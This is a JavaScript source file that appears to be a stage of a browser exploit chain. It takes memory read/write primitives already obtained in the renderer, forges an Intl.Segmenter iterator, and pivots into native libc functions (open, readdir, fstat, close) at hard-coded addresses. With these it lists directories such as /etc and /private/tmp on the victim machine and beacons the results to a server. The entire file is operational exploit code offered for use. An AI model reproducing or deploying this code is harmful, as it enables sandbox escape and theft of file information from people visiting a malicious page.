/* nc126 live compatibility bridge: attaches opendir/readdir/closedir/listdir/
   gate/parseDirents/readdirFd to the OLD nc-native window.sys (served
   unchanged for chain heap layout), using our own forged-_dirdesc + pivot
   _readdir staging.  Loaded after the page script (via probe.js), hooks the
   window.sys assignment; if URL has rdtest=1 runs the P0->P1->P2 probe
   synchronously in the /pl/arr row burst. */
(function () {
  "use strict";
  if (typeof window === "undefined") return;
  var RD_TBL = {
    _readdir: { slot: "0x271422100", target: "0x187f04880" },
    pivot: { slot: "0x1eb3a9308", target: "0x1a353425c" },
    _close: { slot: "0x271421f60", target: "0x237ef82d8" },
    _open: { slot: "0x2714220c8", target: "0x237efd758" },
    _fstat64: { slot: "0x1e84fc320", target: "0x237ef83d4" },
    _stat64: { slot: "0x1e84fc308", target: "0x237efd83c" }
  };
  var M = 0x7fffffffffn, MAGIC = 0x345ad82cn,
      ABF = 0x61002000210061n, SENT = 0x5a5a5a5a5a5a5a5an,
      NIL_ARM = 0xC000000000000000n,
      UT_NIL = 0x0001000000000000n, UT_CHUNK = 0x8000000100000000n;
  var ran = false;
  function postExt(tag, val) {
    var s;
    try { s = (typeof val === "string") ? val : JSON.stringify(val); }
    catch (e) { s = String(val); }
    var u = "/beacon/" + encodeURIComponent("nc/rd_eval_" + tag) +
            "?v=" + encodeURIComponent(String(s).slice(0, 4000));
    try { if (navigator.sendBeacon && navigator.sendBeacon(u)) return; } catch (e) {}
    try { (new Image()).src = u; } catch (e) {}
  }
  function install(sys) {
    if (!sys || sys.__rdExt) return;
    var R = window.__rr, W = window.write64Any, A = window.addrof;
    var X = window.NCX, pg = window.__pg;
    if (typeof R !== "function" || typeof W !== "function" ||
        typeof A !== "function" || !X || !pg || pg.g !== 1) return;
    var S = pg.S, Q = pg.Tb, T = pg.T, pf = pg.pf;
    var V = X.V, bits = X.bits, mkf = X.f;
    var SQ = {};
    function readGate(name) {
      var d = RD_TBL[name];
      if (!d) return null;
      var q = R(BigInt(d.slot) + S);
      if (q != null && (q & M) === (BigInt(d.target) + S)) { SQ[name] = q; return q; }
      return null;
    }
    for (var gn in RD_TBL) readGate(gn);
    var C = X.mk(1024), h = R(A(C) + 8n);
    var T2 = X.mk(24), B = R(A(T2) + 8n);
    if (!h || !B || (B & 7n) !== 0n || !SQ.pivot) return;
    var XS = "";
    for (var xi = 0; xi < 200; xi++) XS += "a! ";
    var nl = R(pf + 0x18n) || 0n;
    function encU8(s) {
      var out = [], i, c, t = String(s);
      for (i = 0; i < t.length && out.length < 512; i++) {
        c = t.codePointAt(i);
        if (c > 0xffff) i++;
        if (c < 0x80) out.push(c);
        else if (c < 0x800) out.push(0xc0 | (c >> 6), 0x80 | (c & 63));
        else if (c < 0x10000) out.push(0xe0 | (c >> 12), 0x80 | ((c >> 6) & 63), 0x80 | (c & 63));
        else out.push(0xf0 | (c >> 18), 0x80 | ((c >> 12) & 63), 0x80 | ((c >> 6) & 63), 0x80 | (c & 63));
      }
      return out;
    }
    function qwOf(b, off) {
      var q = 0n, i;
      for (i = 0; i < 8; i++) q |= BigInt(b[off + i] || 0) << BigInt(8 * i);
      return q;
    }
    function stageQ(b, idx) {
      var out = [], k, n = b.length + (b.length % 8 === 0 ? 8 : 0);
      for (k = 0; k < n; k += 8) out.push([idx + k / 8, qwOf(b, k)]);
      return out;
    }
    function applyQ(pairs) {
      for (var i = 0; i < pairs.length; i++) C[pairs[i][0]] = mkf(BigInt.asUintN ? pairs[i][1] : pairs[i][1]);
      return 1;
    }
    function fresh(fill, prep) {
      var g = new Intl.Segmenter("en", { granularity: "sentence" }).segment(XS);
      var t = g[Symbol.iterator]();
      var u = (R(A(t) + 0x10n) || 0n) + 0x88n;
      if ((R(u) & 0xffffffffn) !== MAGIC) return null;
      var i, tq;
      for (i = 0; i < 14; i++) {
        tq = R(pf + 8n * BigInt(i));
        if (!tq) tq = nl;
        if (!V(Q + 8n * BigInt(i), tq)) return null;
      }
      if (fill != null) C.fill(mkf(fill));
      if (prep) prep();
      if (!V(u + 0x18n, UT_NIL) || !V(u + 0x20n, 1n) ||
          !V(u + 0x28n, UT_CHUNK) || !V(u + 0x30n, h) ||
          !V(u + 0x38n, Q) || !V(u + 0x70n, 1n)) return null;
      return { t: t, u: u };
    }
    function pivot(fn, x0, x1, fill, prep) {
      if (!SQ[fn]) return { e: "slot:" + fn };
      if (x1 === 0n || x1 === 0) return { e: "x1zero" };
      var f = fresh(fill == null ? ABF : fill, prep);
      if (!f) return { e: "plant" };
      var q = SQ[fn];
      T[4] = mkf(SQ.pivot);
      if (R(Q + 0x20n) !== SQ.pivot) return { e: "tab" };
      var c = R(f.u + 0x28n) & 0xffffffffn;
      if (!V(f.u + 0x10n, x1)) return { e: "x1" };
      if (!V(f.u + 0x00n, q)) return { e: "fn" };
      if (!V(f.u + 0x08n, x0)) return { e: "x0" };
      var xe = "";
      try { f.t.next(); } catch (x) { xe = String(x && x.message || x).slice(0, 80); }
      return { u: f.u, n: Number((R(f.u + 0x28n) & 0xffffffffn) - c), xe: xe };
    }
    function dtypeName(t) {
      if (t === 4) return "dir";
      if (t === 8) return "file";
      if (t === 10) return "link";
      if (t === 2) return "chr";
      if (t === 6) return "blk";
      if (t === 12) return "sock";
      if (t === 1) return "fifo";
      return "unknown";
    }
    function u64le(b, o) {
      var q = 0n, i;
      for (i = 0; i < 8; i++) q |= BigInt(b[o + i] || 0) << BigInt(8 * i);
      return q;
    }
    function parseDirentBytes(bytes, size, opts) {
      opts = opts || {};
      var keepDot = !!opts.dot;
      var limit = Math.min(Number(size == null ? bytes.length : size) | 0, bytes.length | 0);
      if (limit < 0) limit = 0;
      var entries = [], off = 0, raw = 0;
      while (off + 24 <= limit) {
        var reclen = (bytes[off + 16] | 0) | ((bytes[off + 17] | 0) << 8);
        var namlen = (bytes[off + 18] | 0) | ((bytes[off + 19] | 0) << 8);
        var dtype = bytes[off + 20] | 0;
        if (reclen === 0 || reclen < 24 || (reclen & 7) ||
            reclen > limit - off || namlen > reclen - 21) break;
        var name = "", i;
        for (i = 0; i < namlen; i++) name += String.fromCharCode(bytes[off + 21 + i] | 0);
        raw++;
        if (keepDot || (name !== "." && name !== "..")) {
          var ino = u64le(bytes, off);
          var seek = u64le(bytes, off + 8);
          entries.push({ name: name, type: dtypeName(dtype), typeNum: dtype,
                         ino: "0x" + ino.toString(16), seekoff: Number(seek),
                         namlen: namlen, reclen: reclen });
        }
        off += reclen;
      }
      return { entries: entries, raw: raw, used: off };
    }
    function chunkBytes(idx, nbytes) {
      var out = new Array(nbytes), q, qi, j;
      for (qi = 0; qi < nbytes; qi += 8) {
        q = (typeof C[idx + (qi >> 3)] === "number") ? bits(C[idx + (qi >> 3)]) : 0n;
        for (j = 0; j < 8 && qi + j < nbytes; j++)
          out[qi + j] = Number((q >> BigInt(8 * j)) & 0xffn);
      }
      return out;
    }
    function prepFakeDir(fd) {
      return function () {
        var i, z;
        for (i = 32; i < 49; i++) C[i] = mkf(0n);
        C[32] = mkf(BigInt((Number(fd) | 0) >>> 0));
        C[33] = mkf(0n); C[34] = mkf(0n);
        C[35] = mkf(h + 0x800n); C[36] = mkf(0x1000n);
        C[39] = mkf(0n); C[40] = mkf(0x32aaaba7n);
        C[48] = mkf(h + 0x700n);
        C[224] = mkf(0n); C[225] = mkf(0n); C[226] = mkf(SENT); C[227] = mkf(0n);
        for (z = 256; z < 768; z++) C[z] = mkf(0n);
      };
    }
    function doReaddir(fd, state, opts) {
      if (!SQ._readdir) return { e: "slot:_readdir" };
      opts = opts || {};
      var r = pivot("_readdir", h + 0x100n, 1n, ABF, prepFakeDir(fd));
      if (r.e) return r;
      var qsz = (typeof C[34] === "number") ? bits(C[34]) : 0n;
      var size = Number(qsz);
      if (!isFinite(size) || size < 0) size = 0;
      if (size > 0x1000) size = 0x1000;
      var qbp = (typeof C[226] === "number") ? bits(C[226]) : null;
      var basep = (qbp != null && qbp !== SENT) ? Number(qbp) : null;
      var parsed = size > 0 ? parseDirentBytes(chunkBytes(256, size), size, opts)
                            : { entries: [], raw: 0, used: 0 };
      var gap = 0;
      if (state && size > 0) {
        if (state.lastBasep != null) {
          if (basep == null || BigInt(basep) !== state.lastBasep + BigInt(state.lastSize)) gap = 1;
        }
        state.lastBasep = (basep == null) ? null : BigInt(basep);
        state.lastSize = size;
      }
      if (state) state.batches = (state.batches || 0) + 1;
      var out = { entries: parsed.entries, count: parsed.entries.length,
                  raw: parsed.raw, done: parsed.raw === 0,
                  batch: state ? state.batches : 1, k: r.n,
                  size: size, basep: basep, gap: gap };
      if (state) out.dir = state.id;
      if (r.xe) out.xe = r.xe;
      return out;
    }
    function fstatFd(fd) {
      for (var i = 0; i < 18; i++) T2[i] = mkf(SENT);
      var r = pivot("_fstat64", BigInt(fd), B);
      if (r.e) return null;
      var q0 = (typeof T2[0] === "number") ? bits(T2[0]) : null;
      var q1 = (typeof T2[1] === "number") ? bits(T2[1]) : null;
      if (q0 == null || q0 === SENT) return null;
      return { q0: q0, ino: q1, mode: Number((q0 >> 32n) & 0xffffn) };
    }
    function scanDirFds() {
      var out = [], j, st;
      for (j = 3; j <= 40; j++) {
        st = fstatFd(j);
        if (st && (st.mode & 0o170000) === 0o040000)
          out.push({ fd: j, ino: st.ino });
      }
      return out;
    }
    function ownOpenDir(path) {
      if (!SQ._open || !SQ._fstat64) return { e: "nofd" };
      var pre = scanDirFds(), preSet = {};
      for (var i = 0; i < pre.length; i++) preSet[pre[i].fd] = 1;
      var b = encU8(path);
      var prep = function () { applyQ(stageQ(b, 64)); };
      var r = pivot("_open", h + 0x200n, 0x1000000n, ABF, prep);
      if (r.e) return r;
      var post = scanDirFds(), nw = [];
      for (var j = 0; j < post.length; j++) if (!preSet[post[j].fd]) nw.push(post[j]);
      if (!nw.length) return { e: "nofd" };
      for (var k = 1; k < nw.length; k++) pivot("_close", BigInt(nw[k].fd), 1n);
      return { fd: nw[0].fd, fds: nw.map(function (x) { return x.fd; }),
               ino: "0x" + nw[0].ino.toString(16), nm: nw.length, path_used: path };
    }
    var DIRS = {}, nextDir = 1;
    function guardClose(fd) { if (SQ._close) return pivot("_close", BigInt(fd), 1n); return { e: "slot:_close" }; }
    sys.gate = function (name) {
      var d = RD_TBL[name];
      if (!d) return { e: "slot", name: name };
      var q = R(BigInt(d.slot) + S);
      return { name: name, slot: d.slot, target: d.target,
               S: "0x" + S.toString(16),
               qword: q == null ? null : "0x" + q.toString(16),
               masked: q == null ? null : "0x" + (q & M).toString(16),
               want: "0x" + (BigInt(d.target) + S).toString(16),
               ok: q != null && (q & M) === (BigInt(d.target) + S),
               inSys: !!SQ[name] };
    };
    sys.parseDirents = function (bytes, size, opts) {
      if (!bytes || typeof bytes.length !== "number") return { e: "bytes" };
      var r = parseDirentBytes(bytes, size, opts);
      return { entries: r.entries, count: r.entries.length, raw: r.raw, used: r.used };
    };
    sys.opendir = function (path) {
      if (!SQ._readdir) return { e: "slot:_readdir" };
      if (path == null) return { e: "path" };
      var p = String(path), st = null;
      try { st = sys.stat64(p); } catch (e) {}
      if ((!st || st.e) && !/\/$/.test(p)) {
        try { var st2 = sys.stat64(p + "/"); if (st2 && !st2.e) { p = p + "/"; st = st2; } } catch (e) {}
      }
      var op = null;
      if (st && !st.e) {
        var mode = parseInt(String(st.mode || "0").replace(/^0o/, ""), 8);
        if ((mode & 0o170000) !== 0o040000) return { e: "notdir", path: p, mode: st.mode };
        try { op = sys.probe(p, 0x1000000, { keep: 1 }); } catch (e) { op = null; }
      }
      if (!op || op.e || !op.fds || !op.fds.length) {
        try { op = ownOpenDir(p); } catch (e) { op = { e: "throw" }; }
      }
      if (!op || op.e) return op || { e: "nofd" };
      var keep = op.fd, j;
      for (j = 1; j < op.fds.length; j++) guardClose(op.fds[j]);
      var id = nextDir++;
      DIRS[id] = { id: id, path: p, fd: keep, ino: op.ino,
                   batches: 0, lastBasep: null, lastSize: 0 };
      return { id: id, dir: id, handle: id, path: p, fd: keep,
               ino: op.ino, nm: op.fds.length, closed: op.fds.length - 1,
               via: op.via || "probe" };
    };
    sys.readdir = function (id, opts) {
      var hd = DIRS[Number(id)];
      if (!hd) return { e: "dir", note: "no such directory handle (closed?)" };
      return doReaddir(hd.fd, hd, opts);
    };
    sys.readdirFd = function (fd, opts) {
      fd = Number(fd);
      if (!isFinite(fd)) return { e: "fd" };
      return doReaddir(fd, null, opts);
    };
    sys.closedir = function (id) {
      var hd = DIRS[Number(id)];
      if (!hd) return { e: "dir", note: "no such directory handle (closed?)" };
      var r = guardClose(hd.fd);
      if (r.e) return r;
      delete DIRS[Number(id)];
      return { closed: true, dir: hd.id, fd: hd.fd };
    };
    sys.listdir = function (path, opts) {
      opts = opts || {};
      var od = sys.opendir(path);
      if (od.e) return od;
      var entries = [], batches = 0, done = false, gap = 0;
      var maxB = Math.min(Math.max(1, (opts.maxBatches | 0) || 64), 256);
      try {
        while (!done && batches < maxB) {
          var r = sys.readdir(od.id, opts);
          if (r.e) return r;
          batches++;
          if (r.gap) gap = 1;
          for (var i = 0; i < r.entries.length; i++) entries.push(r.entries[i]);
          done = !!r.done;
          if (!done && r.count === 0 && r.raw === 0) break;
        }
      } finally { sys.closedir(od.id); }
      var out = { path: od.path, entries: entries, count: entries.length,
                  batches: batches, done: done, gap: gap };
      if (!done) out.truncated = true;
      return out;
    };
    function readdirLive(log, opts) {
      opts = opts || {};
      function lg(tag, val) {
        if (typeof log !== "function") return;
        var s;
        try { s = (typeof val === "string") ? val : JSON.stringify(val); } catch (e) { s = String(val); }
        try { log(tag, s); } catch (e) {}
      }
      var out = {};
      var g = sys.gate("_readdir");
      out.p0 = g; lg("p0", g);
      if (!g || g.ok !== true) { out.stop = "gate"; lg("stop", { stop: "gate" }); return out; }
      var dry = sys.readdirFd(-1);
      out.p1 = dry; lg("p1", dry);
      if (!dry || dry.e) { out.stop = "dry"; lg("stop", { stop: "dry" }); return out; }
      var cands = [];
      function add(p) { p = p && String(p); if (p && cands.indexOf(p) < 0) cands.push(p); }
      if (opts.dir) add(opts.dir);
      try { var tmp = sys.status().tmp; if (tmp) add(tmp); } catch (e) {}
      try { var cw = sys.getcwd(); if (typeof cw === "string") add(cw); } catch (e) {}
      add("/etc"); add("/private/tmp");
      var tried = [], chosen = null, i;
      for (i = 0; i < cands.length && !chosen; i++) {
        var p = cands[i], od = sys.opendir(p);
        var rec = { path: p.length > 80 ? p.slice(0, 77) + "..." : p,
                    e: od && od.e ? od.e : null,
                    fd: od && !od.e ? od.fd : null,
                    via: od && !od.e ? (od.via || "probe") : null };
        if (od && !od.e && od.path !== p) rec.path_used = od.path;
        tried.push(rec); lg("p2_open", rec);
        if (od && !od.e) chosen = { path: od.path, od: od };
      }
      out.tried = tried;
      if (!chosen) { out.p2 = { e: "nodir", tried: tried }; lg("p2", out.p2); return out; }
      var path = chosen.path, handle = chosen.od;
      var entries = [], batches = 0, done = false, gap = 0, lastR = null;
      var maxB = Math.min(Math.max(1, (opts.maxBatches | 0) || 8), 64);
      while (!done && batches < maxB) {
        var r = sys.readdir(handle.id, { dot: false });
        if (r.e) { out.p2 = { e: "readdir", why: r }; lg("p2", out.p2); break; }
        batches++;
        if (r.gap) gap = 1;
        for (var j = 0; j < r.entries.length; j++) entries.push(r.entries[j]);
        lastR = r;
        done = !!r.done;
        if (!done && r.count === 0 && r.raw === 0) break;
      }
      try { sys.closedir(handle.id); } catch (e) {}
      var cut = entries.slice(0, opts.maxEntries || 1024);
      out.p2 = { path: path, batches: batches, done: done, gap: gap,
                 count: entries.length, k: lastR ? lastR.k : null,
                 lastSize: lastR ? lastR.size : null,
                 lastBasep: lastR ? lastR.basep : null, entries: cut };
      lg("p2", { path: path, batches: batches, done: done, gap: gap,
                 count: entries.length, k: lastR ? lastR.k : null,
                 size: lastR ? lastR.size : null,
                 names: cut.slice(0, 32).map(function (e) { return e.name; }) });
      for (var ci = 0; ci < cut.length; ci += 16) {
        lg("p2e_" + ci, { i: ci, n: cut.length, path: path,
                          e: cut.slice(ci, ci + 16) });
      }
      var ver = [], ncheck = Math.min(cut.length, opts.maxVerify || 32);
      for (var m = 0; m < ncheck; m++) {
        var e = cut[m];
        var child = path.replace(/\/+$/, "") + "/" + e.name;
        var cs = null;
        try { cs = sys.lstat64(child); } catch (x) {}
        if ((!cs || cs.e) && e.type === "dir") {
          try { cs = sys.stat64(child + "/"); } catch (x) {}
        }
        var mode = (cs && !cs.e) ? parseInt(String(cs.mode || "0").replace(/^0o/, ""), 8) : 0;
        var fmt = mode & 0o170000;
        var tmap = fmt === 0o040000 ? "dir" : fmt === 0o100000 ? "file" :
                   fmt === 0o120000 ? "link" : fmt === 0o020000 ? "chr" :
                   fmt === 0o060000 ? "blk" : fmt === 0o140000 ? "sock" :
                   fmt === 0o010000 ? "fifo" : "unknown";
        var okino = !!(cs && !cs.e && cs.ino === e.ino);
        var oktype = !!(cs && !cs.e) && (e.type === "unknown" || e.type === tmap);
        ver.push({ name: e.name.length > 40 ? e.name.slice(0, 37) + "..." : e.name,
                   len: e.name.length, dtype: e.type, dino: e.ino, reclen: e.reclen,
                   stat_ino: cs && !cs.e ? cs.ino : null,
                   stat_mode: cs && !cs.e ? cs.mode : null,
                   stat_size: cs && !cs.e ? cs.size : null,
                   match: okino && oktype });
      }
      out.verify = ver;
      lg("p2_ver", { checked: ver.length,
                     match: ver.filter(function (x) { return x.match; }).length,
                     items: ver });
      lg("p3", { done: done, count: entries.length, gap: gap });
      return out;
    }
    sys.readdirLive = readdirLive;
    sys.__rdExt = 1;
    try { if (window.__nc) window.__nc.readdirLive = readdirLive; } catch (e) {}
    try {
      var qs = String((window.location && window.location.search) || "");
      if (!ran && /(?:^|[?&])rdtest=1(?:&|$)/.test(qs)) {
        ran = true;
        var opts = {};
        var rm = /(?:^|[?&])rddir=([^&]*)/.exec(qs);
        if (rm) { try { opts.dir = decodeURIComponent(rm[1]); } catch (e0) {} }
        var res = readdirLive(function (t, val) { postExt(t, val); }, opts);
        postExt("result", { stop: res.stop || null,
                            p0ok: !!(res.p0 && res.p0.ok),
                            p1size: res.p1 ? res.p1.size : null,
                            p1basep: res.p1 ? res.p1.basep : null,
                            p2count: res.p2 ? res.p2.count : null,
                            p2done: res.p2 ? !!res.p2.done : null,
                            ver: res.verify ? res.verify.length : 0,
                            verMatch: res.verify ? res.verify.filter(function (x) { return x.match; }).length : 0 });
        postExt("ext_done", { ok: 1 });
      }
    } catch (e) { postExt("ext_err", String(e && e.message || e)); }
  }
  window.__rdInstall = install;
  try {
    if (window.sys && !window.sys.__rdExt) install(window.sys);
  } catch (e) { postExt("install_err", String(e && e.message || e)); }
})();
